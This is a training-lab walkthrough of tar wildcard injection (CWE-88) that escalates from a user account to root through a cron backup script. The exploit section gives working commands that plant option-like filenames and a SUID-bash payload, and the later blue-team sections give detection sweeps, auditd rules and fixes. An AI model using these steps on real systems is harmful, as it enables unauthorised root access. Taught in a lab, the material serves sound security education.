# C02 · Station E — Tar Wildcard Injection · ★★★☆

> **Chapter:** [[Chapter-02-Overview]] · **Previous:** [[C02-Station-D-Cron-PATH-Hijack]]
> **Host:** `hollow-backup-01` · **Target:** `/usr/local/sbin/archive.sh` (root cron)
> **In one line:** Root's cron runs `tar czf … *` in a world-writable folder. The **shell** expands `*` into argv **before** tar ever sees it. If we create filenames that look like `tar` options, tar treats them as options — and `--checkpoint-action=exec=` runs our script as root.

> **Jargon kit — skim this once:**
> - **Glob / wildcard** — characters like `*`, `?`, `[a-z]` that the **shell** expands into a list of filenames before launching the command.
> - **argv** — the list of arguments a program receives (`argv[0]`, `argv[1]`, …). After the shell expands `*`, each matching filename becomes its own argv entry.
> - **CWE-88 (argument injection)** — the bug class: untrusted data flows into a command's argument list and becomes options/flags instead of data.
> - **tar `--checkpoint` hook** — tar fires a callback every N records; `--checkpoint-action=exec=CMD` makes that callback **run a shell command**.

Hardest station in Chapter 02 — not because the commands are long, but because the *moment of injection* is in the shell's expansion step, not inside `tar`.

---

## 1. Mission brief

Hollow's nightly archive dutifully tars `/opt/data` into `/opt/backups/data.tgz` every minute — a backup nobody reviews, writing a tarball nobody reads. The script root runs is locked down. The directory it reaches into is not. Two carefully named files, one tick, root hands you a shell.

---

## 2. Recon

### 2.1 What runs on a schedule, as whom?

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-archive
* * * * * root /usr/local/sbin/archive.sh
```

Every minute, as root. Can't edit the schedule file (root-owned 0644). Read what it runs:

```bash
labuser1@target-cron:~$ cat /usr/local/sbin/archive.sh
#!/bin/bash
# archive the data dir -- runs as root via cron
cd /opt/data && /usr/bin/tar czf /opt/backups/data.tgz * >/dev/null 2>&1
```

Four things on the tar line matter:

| Piece | Meaning |
|---|---|
| `cd /opt/data` | sets the working directory — `*` will expand to filenames here |
| `tar czf /opt/backups/data.tgz` | **c**reate, g**z**ip, write to the next-named **f**ile |
| **`*`** | the hole — **unquoted** glob |
| `>/dev/null 2>&1` | silences all output — our exploit will run quietly in cron logs |

### 2.2 What's in the globbed directory, and who owns it?

```bash
labuser1@target-cron:~$ ls -la /opt/data
drwxrwxrwx 2 root     root     4096 ... .                 # ← 0777, you can write here
drwxr-xr-x 1 root     root     4096 ... ..
-rw-r--r-- 1 root     root       12 ... readme.txt
```

`/opt/data` is mode `0777`. Any user can create, rename, or delete entries. The bug in one line:

> **Root's cron is about to run `tar czf … *` from a directory *you can plant files in*, and `*` is expanded by the shell *before* tar ever sees it.**

---

## 3. The flaw

**An unquoted shell wildcard in a privileged command runs over a directory the attacker controls. Filenames become command-line arguments. Tar's `--checkpoint-action=exec=` turns one of those arguments into a root-level command.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>cron fires</b><br/>archive.sh (as root)"] --> B["<b>bash</b>: cd /opt/data<br/>then expand <b>*</b>"]
    B --> C{"<b>/opt/data</b> contains:<br/>--checkpoint=1<br/>--checkpoint-action=exec=sh pwn.sh<br/>pwn.sh<br/>readme.txt"}
    C -->|"shell sorts ASCII:<br/>'-' before letters"| D["<b>argv</b> becomes:<br/>tar czf data.tgz<br/>  <b>--checkpoint=1</b><br/>  <b>--checkpoint-action=exec=sh pwn.sh</b><br/>  pwn.sh  readme.txt"]
    D --> E["<b>tar</b> parses options<br/>(it has no idea they came from filenames)"]
    E -->|"hits record 1,<br/>fires checkpoint hook"| F["sh -c 'sh pwn.sh'<br/><b>runs as root</b>"]
    F --> G["pwn.sh:<br/>cp /bin/bash /tmp/rootbash<br/>chmod 6777 /tmp/rootbash"]
    G -->|"you run it"| H["/tmp/rootbash -p<br/>→ root shell"]
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style D fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style H fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — one real file in /opt/data
labuser1@target-cron:~$ ls -1 /opt/data
readme.txt

# What the shell expands `*` to BEFORE this exploit:
tar czf /opt/backups/data.tgz readme.txt


# AFTER planting four crafted files
labuser1@target-cron:~$ ls -1 /opt/data
--checkpoint=1
--checkpoint-action=exec=sh pwn.sh
pwn.sh
readme.txt

# What the shell NOW expands `*` to (sorted ASCII; '-' comes before letters):
tar czf /opt/backups/data.tgz \
    --checkpoint=1 \
    '--checkpoint-action=exec=sh pwn.sh' \
    pwn.sh \
    readme.txt
```

Tar can't tell these two inputs apart. From its point of view, the admin typed those flags on the command line. It happily arms the checkpoint action and fires it on record 1.

### Full commands

**Four files inside `/opt/data`.** One payload script + two weaponized filenames.

```bash
cd /opt/data

# 1. The payload script (runs AS ROOT when tar fires the hook)
cat > pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x pwn.sh

# 2 + 3. Filenames that look like tar options
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh pwn.sh'
```

Why each piece:

| Command | Purpose |
|---|---|
| `touch -- 'NAME'` | create an empty file named `NAME` |
| `--` | tells `touch` *"end of options"* — needed because the filename **starts with `-`** |
| `'--checkpoint=1'` | tar flag: fire the hook every 1 record |
| `'--checkpoint-action=exec=sh pwn.sh'` | tar flag: when fired, run `sh pwn.sh` through a shell |
| `pwn.sh` | the actual payload — uses the universal SUID-bash primitive (see [[C02-Station-A-Writable-Cron-Script]] §4 for the detailed breakdown) |

Verify the plant:

```bash
labuser1@target-cron:/opt/data$ ls -la
-rw-r--r-- 1 labuser1 labuser1    0 ... --checkpoint=1
-rw-r--r-- 1 labuser1 labuser1    0 ... --checkpoint-action=exec=sh pwn.sh
-rwxr-xr-x 1 labuser1 labuser1   72 ... pwn.sh
-rw-r--r-- 1 root     root       12 ... readme.txt
```

Both `--checkpoint*` entries sit at the top of the listing (ASCII `-` sorts before letters). That's exactly where they need to be on tar's command line.

### Collect

```bash
sleep 65                              # wait for the next minute tick
ls -la /tmp/rootbash
# -rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash   ← setuid + setgid, owner root

/tmp/rootbash -p
# rootbash-5.2# id
# uid=1000(labuser1) ... euid=0(root) ...
# rootbash-5.2# cat /root/flag.txt
# R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`-p` is non-negotiable — without it, bash notices `euid != uid` and demotes EUID back to 1000. Deep-dive in [[C02-Station-A-Writable-Cron-Script]] §4.

---

## 5. Why it works

**One-line mechanic:** The **shell expands `*` into filenames before tar runs**. If we control the filenames, we control tar's argv.

Three layers hand off:

1. **The shell expands `*` before `execve`.** bash walks the current directory, builds a sorted filename list, splices it into argv, *then* calls `execve("tar", argv, …)`. Tar never sees `*`.
2. **Tar parses its argv like any GNU tool.** Positional args that start with `-` are options. Tar never asks the filesystem *"wait, is this actually a filename or did the shell just hand it to me?"* — it can't tell.
3. **`--checkpoint-action=exec=CMD` runs CMD through a shell.** `--checkpoint=N` fires tar's hook every N records; `=1` → every record. `exec=` runs its value through `/bin/sh -c`. The shell word-splits inside the `exec=` value → `sh pwn.sh`.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | plant `pwn.sh` + two `touch --` files in `/opt/data` |
| 0–60s | cron (as root) | sleeps until the next minute boundary |
| 60s | root/bash | `cd /opt/data`; expands `*` → sorted argv including the `--checkpoint*` names |
| 60s | root/tar | parses options; arms the checkpoint action; starts archiving |
| 60s | root/tar hook | hits record 1, runs `sh -c 'sh pwn.sh'` |
| 60s | root/pwn.sh | `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` |
| 61s | labuser1 | `/tmp/rootbash -p; cat /root/flag.txt` → `R2R{…}` |

---

## 6. Pitfalls

1. **`touch --checkpoint=1` without `--` errors out.** `touch` tries to parse `--checkpoint=1` as its own flag. The `--` convention means *"everything after this is positional, even if it starts with `-`"*. Same for `rm`, `mv`, `cp` on `-`-prefixed names. To clean up later: `rm -- '--checkpoint=1' '--checkpoint-action=exec=sh pwn.sh'`.
2. **Sort order matters.** `*` expansion is alphabetical (ASCII). `-` (0x2D) sorts *before* letters, so `--checkpoint*` lands first in argv — *exactly* what tar needs (options before filenames). If the admin had quoted the glob (`"*"`) or added `--` (`tar czf … -- *`), the bug would die.
3. **The space in the filename is deliberate.** `--checkpoint-action=exec=sh pwn.sh` has a space. On the filesystem it's one file. On tar's command line it's one argv entry. Tar hands `sh pwn.sh` to a shell, which word-splits it into two arguments. That's how our payload gets invoked.
4. **Cleanup: those filenames re-fire every minute.** Once `--checkpoint-action=…` is in `/opt/data`, every tick re-runs your payload. Loud. From your rootbash:
   ```bash
   /tmp/rootbash -p -c 'rm -- "/opt/data/--checkpoint=1" "/opt/data/--checkpoint-action=exec=sh pwn.sh" "/opt/data/pwn.sh"'
   ```
5. **The classic rootbash pitfalls still apply** — sticky bit on `/tmp`, `mkdir /tmp/rootbash` trap, stale `/tmp/rootbash` from a previous station. All covered in [[C02-Station-A-Writable-Cron-Script]] §6.
6. **`-p` on rootbash.** Without `-p`, bash resets EUID → UID on startup and you fall back to labuser1. Always `-p`.

---

## 7. Blue team: detect

**Find cron-run scripts that use an unquoted wildcard inside a vulnerable command:**

```bash
grep -RhnE 'tar|chown|chmod|rsync|zip|7z|scp' \
  $(grep -RhE '^\*' /etc/crontab /etc/cron.d 2>/dev/null \
    | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' | sort -u) \
  2>/dev/null \
  | grep -E '[^"\x27]\*([[:space:]]|$)'
```

Pulls every absolute path from cron files, greps those scripts for common archive/file-op commands, keeps lines where `*` is not inside quotes and is at end-of-word.

**Pair with a world-writable directory sweep** (catches the setup, not just the usage):

```bash
find / -xdev -type d -perm -0002 ! -path '/proc/*' ! -path '/sys/*' 2>/dev/null
```

**Runtime (auditd) — a `/bin/sh` child of `/usr/bin/tar` as root is almost always wrong:**

```
-a always,exit -F arch=b64 -S execve -F exe=/bin/sh -F euid=0 -k rtr_sh_root
-w /opt/data -p wa -k rtr_data_write
```

Linux audit can't filter on *parent* exe directly (the `ppid` field only takes PIDs). So: catch every root `sh` exec and triage. Review hits with `ausearch -k rtr_sh_root`; flag any event whose parent `comm` is `tar` or whose cwd is `/opt/data`. The watch rule catches `-`-prefixed filenames landing in the data dir in the first place.

---

## 8. Blue team: fix

**Immediate — lock the directory:**

```bash
chown root:root /opt/data
chmod 0755 /opt/data
```

Only root can create/rename files inside; the wildcard has nothing hostile to expand to.

**Structural — fix the *command* too** (so a future writable directory doesn't resurrect the bug):

- **Never run `tar *` (or any `*`) over an untrusted directory.** Use `--` to end option parsing:
  ```bash
  cd /opt/data && /usr/bin/tar czf /opt/backups/data.tgz -- *
  ```
- **Better — no glob at all.** Pass a NUL-delimited file list:
  ```bash
  find /opt/data -mindepth 1 -maxdepth 1 -print0 \
    | /usr/bin/tar czf /opt/backups/data.tgz --null -T - -C /opt/data
  ```
- **Or use `-C dir .`** — paths become `./something`, which don't look like options:
  ```bash
  tar czf out.tgz -C /opt/data .
  ```
- **Run backups as an unprivileged service account**, not root. The archive target can be root-writable via setgid-group ownership.

---

## 9. What you learned

- **The shell runs before tar does.** The *entire* wildcard-injection class lives in that one sentence. Every glob (`*`, `?`, `[a-z]`) is expanded by the shell into argv before `execve`. Whatever `tar` (or `chown`, `chmod`, `rsync`, `scp`, `zip`, `7z`) sees is already the attacker's choice when the attacker controls filenames in the globbed directory.
- **Argument injection (CWE-88) generalises far beyond tar.** `chown --reference=/tmp/attacker-owned *`, `rsync -e 'sh -c pwn' *`, `scp -S /tmp/pwn.sh *` — any command that accepts `--long-option=value` and is called with an unquoted wildcard over a writable directory is a candidate. The recon pattern to carry forward: **unquoted glob + writable directory + privileged caller**.
- **Quoting is not style.** `tar czf out.tgz "*"` passes the literal `*` to tar (errors). `tar czf out.tgz -- *` keeps the glob but stops option parsing. Pick one; never leave a privileged `*` naked.
- **The payload is universal, the trigger is per-station.** `rootbash` + `-p` ends every station in Chapter 02 and most in [[Chapter-01-Overview]]. What changes is *where* you put it: a writable script ([[C02-Station-A-Writable-Cron-Script]]), a sourced config ([[C02-Station-B-Writable-Sourced-Config]]), a drop directory ([[C02-Station-C-Writable-Drop-Dir]]), a PATH shim ([[C02-Station-D-Cron-PATH-Hijack]]), or filenames that become tar options (here).
- **`uid` vs `euid` still rules the ending.** SUID promotes EUID to owner's. `-p` stops bash from undoing it. [[SUID-Privesc-Reference]] for the kernel-level theory.

That closes Chapter 02. Through-line: *a scheduled job is root's code on a timer — root wins by running the minimum privilege needed, over root-owned files in root-owned directories, with absolute paths, parsed (not sourced) configs, and quoted globs.* Carry the `find`/`grep` patterns from each station's §7 into [[Blue-Team-Playbook]]; [[Chapter-03-Overview]] raises the stakes.
